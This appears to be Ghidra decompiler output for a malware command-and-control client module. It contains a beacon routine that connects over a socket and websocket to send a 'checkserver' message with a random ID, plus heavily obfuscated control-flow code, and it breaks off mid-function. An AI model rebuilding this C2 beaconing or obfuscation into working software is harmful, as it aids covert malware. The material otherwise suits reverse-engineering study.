/*
 * agent/net/c2_client.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 5   range: 0x1400773d0 - 0x1400889c0
 *
 * decrypted strings in this module:
 *   0x140077a10  "checkserver;"
 */

/* ---- c2_checkserver @ 0x1400773d0 ---- */
undefined4
c2_checkserver(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
             undefined1 param_5,undefined1 param_6,undefined1 param_7,undefined1 param_8,
             undefined1 param_9,undefined8 param_10,undefined1 param_11,undefined8 param_12,
             undefined1 param_13,undefined1 param_14,undefined1 param_15,undefined1 param_16,
             undefined8 param_17,undefined1 param_18,undefined1 param_19,undefined1 param_20)

{
  undefined1 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined8 uVar4;
  int iVar5;
  undefined4 uVar6;
  longlong lVar7;
  undefined8 uVar8;
  LPCSTR lpString2;
  undefined8 uStackX_20;
  undefined1 uStack0000000000000044;
  undefined1 uStack000000000000006c;
  undefined1 uStack00000000000000c0;
  undefined1 uStack00000000000000c4;
  undefined1 uStack00000000000000c8;
  undefined1 uStack00000000000000cc;
  undefined1 uStack00000000000000f0;
  undefined1 uStack0000000000000170;
  undefined8 uStack_8;
  
  uStack_8 = 0x1400773da;
  lVar7 = FUN_1400a69b0();
  lVar7 = -lVar7;
  *(undefined8 *)(&param_19 + lVar7) = param_2;
  *(undefined8 *)(&param_18 + lVar7) = param_1;
  *(undefined8 *)(&param_9 + lVar7) = 0xffffffffffffffff;
  *(undefined8 *)(&param_15 + lVar7) = 0;
  *(undefined8 *)(&param_11 + lVar7) = 0;
  *(longlong *)((longlong)&uStackX_20 + lVar7) = (longlong)register0x00000020 + lVar7 + 0x270;
  *(undefined4 *)(&param_5 + lVar7) = 0x100;
  *(undefined8 *)(&param_6 + lVar7) = 0;
  *(undefined8 *)(&param_7 + lVar7) = 0;
  *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x14007744a;
  iVar5 = WideCharToMultiByte(0xfde9,0,*(LPCWSTR *)(&param_18 + lVar7),-1,
                              *(LPSTR *)((longlong)&uStackX_20 + lVar7),*(int *)(&param_5 + lVar7),
                              *(LPCSTR *)(&param_6 + lVar7),*(LPBOOL *)(&param_7 + lVar7));
  *(int *)((longlong)&param_17 + lVar7 + 4) = iVar5;
  if (*(int *)((longlong)&param_17 + lVar7 + 4) < 1) {
    *(undefined4 *)(&param_8 + lVar7) = 0;
  }
  else {
    *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x14007747b;
    iVar5 = (*DAT_1400c3848)(0x202);
    if (iVar5 == 0) {
      *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400774a2;
      FUN_140040280(&uStack00000000000000c0 + lVar7,0,0x30);
      *(undefined4 *)(&uStack00000000000000c4 + lVar7) = 2;
      *(undefined4 *)(&uStack00000000000000c8 + lVar7) = 1;
      *(undefined4 *)(&uStack00000000000000cc + lVar7) = 6;
      *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400774e9;
      iVar5 = (*DAT_1400c3878)((longlong)register0x00000020 + lVar7 + 0x270,
                               *(undefined8 *)(&param_19 + lVar7),&uStack00000000000000c0 + lVar7,
                               &param_15 + lVar7);
      if ((iVar5 == 0) && (*(longlong *)(&param_15 + lVar7) != 0)) {
        *(undefined8 *)(&param_11 + lVar7) = *(undefined8 *)(&param_15 + lVar7);
        while (*(longlong *)(&param_11 + lVar7) != 0) {
          uVar6 = *(undefined4 *)(*(longlong *)(&param_11 + lVar7) + 0xc);
          uVar2 = *(undefined4 *)(*(longlong *)(&param_11 + lVar7) + 8);
          uVar3 = *(undefined4 *)(*(longlong *)(&param_11 + lVar7) + 4);
          *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077541;
          uVar8 = (*DAT_1400c3850)(uVar3,uVar2,uVar6);
          *(undefined8 *)(&param_9 + lVar7) = uVar8;
          if (*(longlong *)(&param_9 + lVar7) != -1) {
            uVar8 = *(undefined8 *)(*(longlong *)(&param_11 + lVar7) + 0x10);
            uVar4 = *(undefined8 *)(*(longlong *)(&param_11 + lVar7) + 0x20);
            *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077570;
            iVar5 = (*DAT_1400c3858)(*(undefined8 *)(&param_9 + lVar7),uVar4,uVar8);
            if (iVar5 == 0) break;
            *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077585;
            (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
            *(undefined8 *)(&param_9 + lVar7) = 0xffffffffffffffff;
          }
          *(undefined8 *)(&param_11 + lVar7) =
               *(undefined8 *)(*(longlong *)(&param_11 + lVar7) + 0x28);
        }
        *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400775b1;
        (*DAT_1400c3880)(*(undefined8 *)(&param_15 + lVar7));
        if (*(longlong *)(&param_9 + lVar7) == -1) {
          *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400775bf;
          (*DAT_1400c3868)();
          *(undefined4 *)(&param_8 + lVar7) = 0;
        }
        else {
          *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400775ec;
          websocket_handshake(&uStack00000000000000f0 + lVar7,0x80,
                        (LPSTR)((longlong)register0x00000020 + lVar7 + 0x370),0x200);
          *(undefined4 *)(&uStack0000000000000044 + lVar7) = 0;
          *(undefined4 *)(&uStack000000000000006c + lVar7) = 0;
          while ((&uStack00000000000000f0)[*(int *)(&uStack000000000000006c + lVar7) + lVar7] !=
                 '\0') {
            uVar1 = (&uStack00000000000000f0)[*(int *)(&uStack000000000000006c + lVar7) + lVar7];
            iVar5 = *(int *)(&uStack0000000000000044 + lVar7);
            *(int *)(&uStack0000000000000044 + lVar7) = iVar5 + 1;
            *(undefined1 *)((longlong)register0x00000020 + (longlong)iVar5 + lVar7 + 0x570) = uVar1;
            *(int *)(&uStack000000000000006c + lVar7) =
                 *(int *)(&uStack000000000000006c + lVar7) + 1;
          }
          *(undefined4 *)(&param_13 + lVar7) = 0;
          while (*(char *)((longlong)register0x00000020 +
                          (longlong)*(int *)(&param_13 + lVar7) + lVar7 + 0x270) != '\0') {
            uVar1 = *(undefined1 *)
                     ((longlong)register0x00000020 +
                     (longlong)*(int *)(&param_13 + lVar7) + lVar7 + 0x270);
            iVar5 = *(int *)(&uStack0000000000000044 + lVar7);
            *(int *)(&uStack0000000000000044 + lVar7) = iVar5 + 1;
            *(undefined1 *)((longlong)register0x00000020 + (longlong)iVar5 + lVar7 + 0x570) = uVar1;
            *(int *)(&param_13 + lVar7) = *(int *)(&param_13 + lVar7) + 1;
          }
          *(undefined4 *)((longlong)&param_12 + lVar7 + 4) = 0;
          while (*(char *)((longlong)register0x00000020 +
                          (longlong)*(int *)((longlong)&param_12 + lVar7 + 4) + lVar7 + 0x370) !=
                 '\0') {
            uVar1 = *(undefined1 *)
                     ((longlong)register0x00000020 +
                     (longlong)*(int *)((longlong)&param_12 + lVar7 + 4) + lVar7 + 0x370);
            iVar5 = *(int *)(&uStack0000000000000044 + lVar7);
            *(int *)(&uStack0000000000000044 + lVar7) = iVar5 + 1;
            *(undefined1 *)((longlong)register0x00000020 + (longlong)iVar5 + lVar7 + 0x570) = uVar1;
            *(int *)((longlong)&param_12 + lVar7 + 4) =
                 *(int *)((longlong)&param_12 + lVar7 + 4) + 1;
          }
          *(undefined1 *)
           ((longlong)register0x00000020 +
           (longlong)*(int *)(&uStack0000000000000044 + lVar7) + lVar7 + 0x570) = 0;
          *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400776f4;
          iVar5 = (*DAT_1400c3828)(*(undefined8 *)(&param_9 + lVar7),
                                   (longlong)register0x00000020 + lVar7 + 0x570,
                                   *(undefined4 *)(&uStack0000000000000044 + lVar7),0);
          if (iVar5 == -1) {
            *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077707;
            (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
            *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x14007770d;
            (*DAT_1400c3868)();
            *(undefined4 *)(&param_8 + lVar7) = 0;
          }
          else {
            *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077739;
            uVar6 = (*DAT_1400c3860)(*(undefined8 *)(&param_9 + lVar7),
                                     (longlong)register0x00000020 + lVar7 + 0x970,0x3ff,0);
            *(undefined4 *)((longlong)&param_10 + lVar7 + 4) = uVar6;
            if (*(int *)((longlong)&param_10 + lVar7 + 4) < 1) {
              *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077752;
              (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
              *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077758;
              (*DAT_1400c3868)();
              *(undefined4 *)(&param_8 + lVar7) = 0;
            }
            else {
              *(undefined1 *)
               ((longlong)register0x00000020 +
               (longlong)*(int *)((longlong)&param_10 + lVar7 + 4) + lVar7 + 0x970) = 0;
              *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077777;
              FUN_140023a00();
              *(char **)(&param_16 + lVar7) = s_K__00000000_1400ab01d + 3;
              if ((*(longlong *)(&param_16 + lVar7) == 0) ||
                 (**(char **)(&param_16 + lVar7) == '\0')) {
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400777ac;
                (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400777b2;
                (*DAT_1400c3868)();
                *(undefined4 *)(&param_8 + lVar7) = 0;
              }
              else {
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400777cc;
                c2_random_id((longlong)(&param_20 + lVar7));
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400777d6;
                lpString2 = (LPCSTR)str_140077a10() /* "checkserver;" */;
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400777ed;
                lstrcpynA(&uStack0000000000000170 + lVar7,lpString2,0x100);
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077803;
                lstrcatA(&uStack0000000000000170 + lVar7,*(LPCSTR *)(&param_16 + lVar7));
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077818;
                lstrcatA(&uStack0000000000000170 + lVar7,";");
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x14007782e;
                lstrcatA(&uStack0000000000000170 + lVar7,&param_20 + lVar7);
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077840;
                FUN_1400167e0(*(undefined8 *)(&param_9 + lVar7),
                              (longlong)(&uStack0000000000000170 + lVar7));
                *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x14007785f;
                uVar6 = (*DAT_1400c3860)(*(undefined8 *)(&param_9 + lVar7),
                                         (longlong)register0x00000020 + lVar7 + 0x970,0x400,0);
                *(undefined4 *)((longlong)&param_10 + lVar7 + 4) = uVar6;
                if (*(int *)((longlong)&param_10 + lVar7 + 4) < 1) {
                  *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x140077878;
                  (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
                  *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x14007787e;
                  (*DAT_1400c3868)();
                  *(undefined4 *)(&param_8 + lVar7) = 0;
                }
                else {
                  iVar5 = *(int *)((longlong)&param_10 + lVar7 + 4);
                  *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400778aa;
                  iVar5 = FUN_140016a20((byte *)((longlong)register0x00000020 + lVar7 + 0x970),iVar5
                                        ,(longlong)register0x00000020 + lVar7 + 0xf10,0x3ff);
                  *(int *)(&param_14 + lVar7) = iVar5;
                  if (*(int *)(&param_14 + lVar7) < 1) {
                    *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400778c3;
                    (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
                    *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400778c9;
                    (*DAT_1400c3868)();
                    *(undefined4 *)(&param_8 + lVar7) = 0;
                  }
                  else {
                    *(undefined1 *)
                     ((longlong)register0x00000020 +
                     (longlong)*(int *)(&param_14 + lVar7) + lVar7 + 0xf10) = 0;
                    *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400778ee;
                    (*DAT_1400c3888)(*(undefined8 *)(&param_9 + lVar7));
                    *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400778f4;
                    (*DAT_1400c3868)();
                    if (*(int *)(&param_14 + lVar7) == 8) {
                      *(undefined4 *)(&param_8 + lVar7) = 1;
                    }
                    else {
                      *(undefined4 *)(&param_8 + lVar7) = 0;
                    }
                  }
                }
              }
            }
          }
        }
      }
      else {
        *(undefined8 *)((longlong)&uStack_8 + lVar7) = 0x1400774fc;
        (*DAT_1400c3868)();
        *(undefined4 *)(&param_8 + lVar7) = 0;
      }
    }
    else {
      *(undefined4 *)(&param_8 + lVar7) = 0;
    }
  }
  return *(undefined4 *)(&param_8 + lVar7);
}

/* ---- c2_random_id @ 0x140077920 ---- */
void c2_random_id(longlong param_1)

{
  ulonglong uVar1;
  ULONGLONG UVar2;
  longlong lVar3;
  ulonglong local_28;
  int local_20;
  longlong local_18 [3];
  
  if (param_1 != 0) {
    local_18[0] = param_1;
    UVar2 = GetTickCount64();
    uVar1 = rdtsc();
    local_28 = UVar2 ^ (ulonglong)local_18 ^
               (CONCAT44((int)((ulonglong)local_18 >> 0x20),(int)uVar1) | uVar1 & 0xffffffff00000000
               );
    Sleep(100);
    lVar3 = str_1400a2010() /* "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789" */;
    for (local_20 = 0; local_20 < 0x10; local_20 = local_20 + 1) {
      local_28 = local_28 << 0xd ^ local_28;
      local_28 = local_28 >> 7 ^ local_28;
      local_28 = local_28 << 0x11 ^ local_28;
      *(undefined1 *)(local_18[0] + local_20) = *(undefined1 *)(lVar3 + local_28 % 0x3f);
    }
    *(undefined1 *)(local_18[0] + 0x10) = 0;
  }
  return;
}

/* ---- str_140077a10 @ 0x140077a10 ---- */
longlong str_140077a10(void)

{
  FUN_1400a4e30(0x1400a7da7,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xf1f);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xf1f;
}

/* ---- c2_client_loop @ 0x140077a60 ---- */
void c2_client_loop(undefined8 param_1,undefined8 param_2)

{
  code *UNRECOVERED_JUMPTABLE_00;
  LPWSTR lpString1;
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  byte bVar12;
  int iVar13;
  uint uVar14;
  int iVar15;
  DWORD DVar16;
  longlong lVar17;
  longlong lVar18;
  longlong lVar19;
  longlong lVar20;
  longlong lVar21;
  longlong lVar22;
  longlong lVar23;
  byte bVar24;
  byte bVar25;
  byte bVar26;
  uint uVar27;
  uint *puVar28;
  ulonglong uVar29;
  ulonglong uVar30;
  HANDLE pvVar31;
  double *pdVar32;
  undefined1 *puVar33;
  undefined1 *puVar34;
  undefined1 *puVar35;
  undefined1 *puVar36;
  uint uVar37;
  uint uVar38;
  LPCWSTR pWVar39;
  ulonglong uVar40;
  ulonglong uVar41;
  uint uVar42;
  undefined8 uVar43;
  undefined8 uVar44;
  ulonglong uVar45;
  uint uVar46;
  uint uVar47;
  bool bVar48;
  undefined8 extraout_XMM0_Qa;
  undefined8 auStack_68 [4];
  undefined8 uStack_48;
  
  uStack_48 = 0x140077a76;
  lVar17 = FUN_1400a69b0();
  lVar17 = -lVar17;
  iVar13 = (int)lVar17;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) = (int)auStack_68 + 0x14eb + iVar13 ^ 0x6e5c48a3
  ;
  *(undefined4 *)((longlong)auStack_68 + lVar17 + 0x14cc) = 0x9773dfc9;
  *(undefined4 *)((longlong)auStack_68 + lVar17 + 0xfb8) = 0x9ed06918;
  *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfa8) = 0x20d2c9873501cf82;
  *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfb0) = DAT_1400a8840;
  *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xdd8) = 0xb27ae72e19ba61f7;
  *(undefined4 *)((longlong)auStack_68 + lVar17 + 0xfc0) = 0xe14e0141;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14c4) = (int)auStack_68 + 0x14c4 + iVar13 ^ 0x20ad2272
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) = (int)auStack_68 + 0x14eb + iVar13 ^ 0x2ad223f3
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + 0x14d4 + iVar13 ^ 0x3b4aeb08
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + 0x14d0 + iVar13 ^ 0xcf7f21bc
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + 0x14e0 + iVar13 ^ 0x81cc88a3
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + 0x14d8 + iVar13 ^ 0xf735798e
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + 0x14dc + iVar13 ^ 0x18029e78
  ;
  *(uint *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + 0x14c8 + iVar13 ^ 0x55f7882;
  *(undefined4 *)((longlong)auStack_68 + lVar17 + 0xde4) = 0x50587fb;
  *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd8) = param_2;
  *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfe0) = param_1;
  if (*(longlong *)((longlong)auStack_68 + lVar17 + 0xfe0) != 0) {
    *(bool *)((longlong)auStack_68 + lVar17 + 0x14c0) =
         (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13) +
           0x3ad6d362 ^ 0x385b0d05) * 0x28dde67 >> 0x15 & 1) == 0;
    if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14c0) & 1) == 0) {
      *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xf18) = &LAB_140077c24;
      UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf18);
                    /* WARNING: Could not recover jumptable at 0x000140077c22. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
      return;
    }
    uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
             0xadf0d6da;
    uVar27 = uVar14 + 0xaac61e5c;
    *(bool *)((longlong)auStack_68 + lVar17 + 0x14b8) =
         (uVar27 + (uVar14 ^ uVar27) * -0x5539e1a3 >> 0x16 & 1) == 0;
    if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14b8) & 1) == 0) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
        *(bool *)((longlong)auStack_68 + lVar17 + 0x14b4) =
             uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
      } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14b4) & 1) != 0);
    }
    *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x38b71043;
    if (*(longlong *)((longlong)auStack_68 + lVar17 + 0xfd8) != 0) {
      *(bool *)((longlong)auStack_68 + lVar17 + 0x14a8) =
           ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
            0xfee22242) * 0x5a0c2080 >> 0x1c & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14a8) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x14a4) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14a4) & 1) != 0);
      }
      uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13
               ^ 0x3a1554c5;
      *(bool *)((longlong)auStack_68 + lVar17 + 0x14a0) =
           ((uVar14 * -0x46ecba80 ^ uVar14 * 0x3572268b >> 0xd) >> 0x10 & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x14a0) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x149c) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x149c) & 1) != 0);
      }
      *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + -0x71eabe89;
      *(code **)((longlong)auStack_68 + lVar17 + 0xe80) = FUN_1400889c0;
      *(undefined8 *)((longlong)auStack_68 + lVar17) = 0x1400781bc;
      (**(code **)((longlong)auStack_68 + lVar17 + 0xe80))
                (*(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfb0));
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1498) =
           (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13)
             + 0x89e9b09d ^ 0x4141f4fa) * 0x42233800 >> 0x13 & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1498) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1494) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1494) & 1) != 0);
      }
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1490) =
           (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13)
             + 0x230d6f9f ^ 0xc67702f3) * -0x2c949800 >> 0x19 & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1490) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x148c) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x148c) & 1) != 0);
      }
      *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x34b81f2b;
      uVar14 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x557dfcbf) -
               (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x557dfcbf);
      uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x17c84e13)) + 0x17c84e17U & 7)
               + uVar14 ^ uVar14;
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1488) = uVar14 == 0;
      uVar14 = uVar27 + uVar14;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1488) & 1) != 0) {
        uVar14 = uVar27;
      }
      UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8550)[(int)uVar14];
      *(undefined8 *)((longlong)auStack_68 + lVar17) = 0x1400783a8;
      (*UNRECOVERED_JUMPTABLE_00)();
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1484) =
           ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
            0x1b308f61) * 0x43502211 >> 0xe & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1484) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1480) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1480) & 1) != 0);
      }
      uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13
               ^ 0xef827c86;
      *(bool *)((longlong)auStack_68 + lVar17 + 0x147c) =
           ((uVar14 * -0x7e952080 ^ uVar14 * -0x66fd2a41 >> 0xd) >> 0xb & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x147c) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1478) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1478) & 1) != 0);
      }
      *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + -0x3d59ca13;
      uVar14 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x2c21b599) -
               (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x2c21b599);
      uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x3316ec39)) + 0x3316ec40U & 7)
               + uVar14 ^ uVar14;
      *(bool *)((longlong)auStack_68 +
               (ulonglong)
               (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x5a5d19bd) -
                     (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x5a5d19bd)) + lVar17 +
               0x1474) = uVar14 == 0;
      uVar14 = uVar27 + uVar14;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1474) & 1) != 0) {
        uVar14 = uVar27;
      }
      UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a85d0)[(int)uVar14];
      *(undefined8 *)((longlong)auStack_68 + lVar17) = 0x1400785c8;
      (*UNRECOVERED_JUMPTABLE_00)();
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1470) =
           ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
            0x308bcfdf) * -0x207afa6f >> 0xe & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1470) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x146c) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x146c) & 1) != 0);
      }
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1468) =
           ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13 ^
            0x244b3e35) * -0x20daa380 >> 0x18 & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1468) & 1) == 0) {
        *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xf70) = &LAB_1400786c7;
        UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf70);
                    /* WARNING: Could not recover jumptable at 0x0001400786c5. Too many branches */
                    /* WARNING: Treating indirect jump as call */
        (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
        return;
      }
      *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + -0x38f4611;
      uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13
               ^ 0xba1c0431;
      uVar27 = uVar14 + 0x78b53dd8;
      *(bool *)((longlong)auStack_68 + lVar17 + 0x1460) =
           (uVar27 + (uVar14 ^ uVar27) * 0x78b53dd9 >> 6 & 1) == 0;
      if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1460) & 1) == 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x145c) =
               uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
        } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x145c) & 1) != 0);
      }
      *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x6209fea1;
      if (DAT_1400c3848 != (code *)0x0) {
        uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0x353063df;
        uVar27 = uVar14 + 0x23ad4da2;
        *(bool *)((longlong)auStack_68 + lVar17 + 0x1458) =
             (uVar27 + (uVar14 ^ uVar27) * 0x23ad4da3 >> 0x1e & 1) == 0;
        if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1458) & 1) == 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
            *(bool *)((longlong)auStack_68 +
                     (ulonglong)
                     (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x23520c5dU ^
